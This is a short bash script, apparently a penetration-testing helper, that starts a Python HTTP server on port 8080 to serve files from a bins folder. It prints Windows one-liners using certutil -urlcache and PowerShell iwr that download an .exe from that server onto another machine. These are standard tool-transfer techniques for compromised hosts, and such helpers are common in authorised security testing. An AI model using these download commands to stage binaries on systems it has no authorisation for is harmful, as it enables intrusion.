
#!/bin/bash
IP=$(hostname -I | awk '{print $1}')
PORT=8080
echo ""
echo "  [+] Serving:  http://$IP:$PORT/bins/"
echo ""
echo "  On Windows (pick one):"
echo "  certutil -urlcache -split -f http://$IP:$PORT/bins/FILE.exe FILE.exe"
echo "  iwr http://$IP:$PORT/bins/FILE.exe -OutFile FILE.exe"
echo ""
cd "$(dirname "$0")"
python3 -m http.server $PORT
